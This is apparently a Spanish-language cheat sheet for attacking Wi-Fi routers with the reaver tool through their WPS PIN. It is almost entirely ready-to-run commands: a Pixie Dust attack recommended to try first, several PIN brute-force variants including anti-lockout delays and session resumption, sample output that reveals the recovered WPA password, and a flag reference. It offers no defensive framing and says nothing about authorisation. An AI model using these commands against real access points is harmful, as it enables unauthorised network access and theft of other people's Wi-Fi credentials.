# reaver — Ataque WPS PIN + Pixie Dust

## Pixie Dust (intentar SIEMPRE primero)
```bash
reaver -i wlan0mon -b [BSSID] -vv -K 1 -N
# -K 1 = Pixie Dust | -N = no NACK | -vv = verbose maximo

# Exito:
# [+] WPS PIN: '12345678'
# [+] WPA PSK: 'la_contraseña_real'
```

## PIN Brute Force
```bash
reaver -i wlan0mon -b [BSSID] -vv                          # basico
reaver -i wlan0mon -b [BSSID] -vv -d 10 -r 3:60           # anti-lockout
reaver -i wlan0mon -b [BSSID] -vv -d 10 --no-nacks        # retomar sesion
reaver -i wlan0mon -b [BSSID] -p 12345670 -vv             # PIN especifico
```

## Flags Completos
```
-i [iface]   interfaz monitor
-b [BSSID]   AP objetivo
-vv          verbose maximo
-K [1|2]     Pixie Dust
-N / --no-nacks  no enviar NACK
-d [N]       delay entre pines (seg)
-r [N:M]     N intentos cada M segundos
-p [PIN]     probar PIN especifico
-c [canal]   canal forzado
-t [N]       timeout por intento
-s [file]    sesion guardada
```
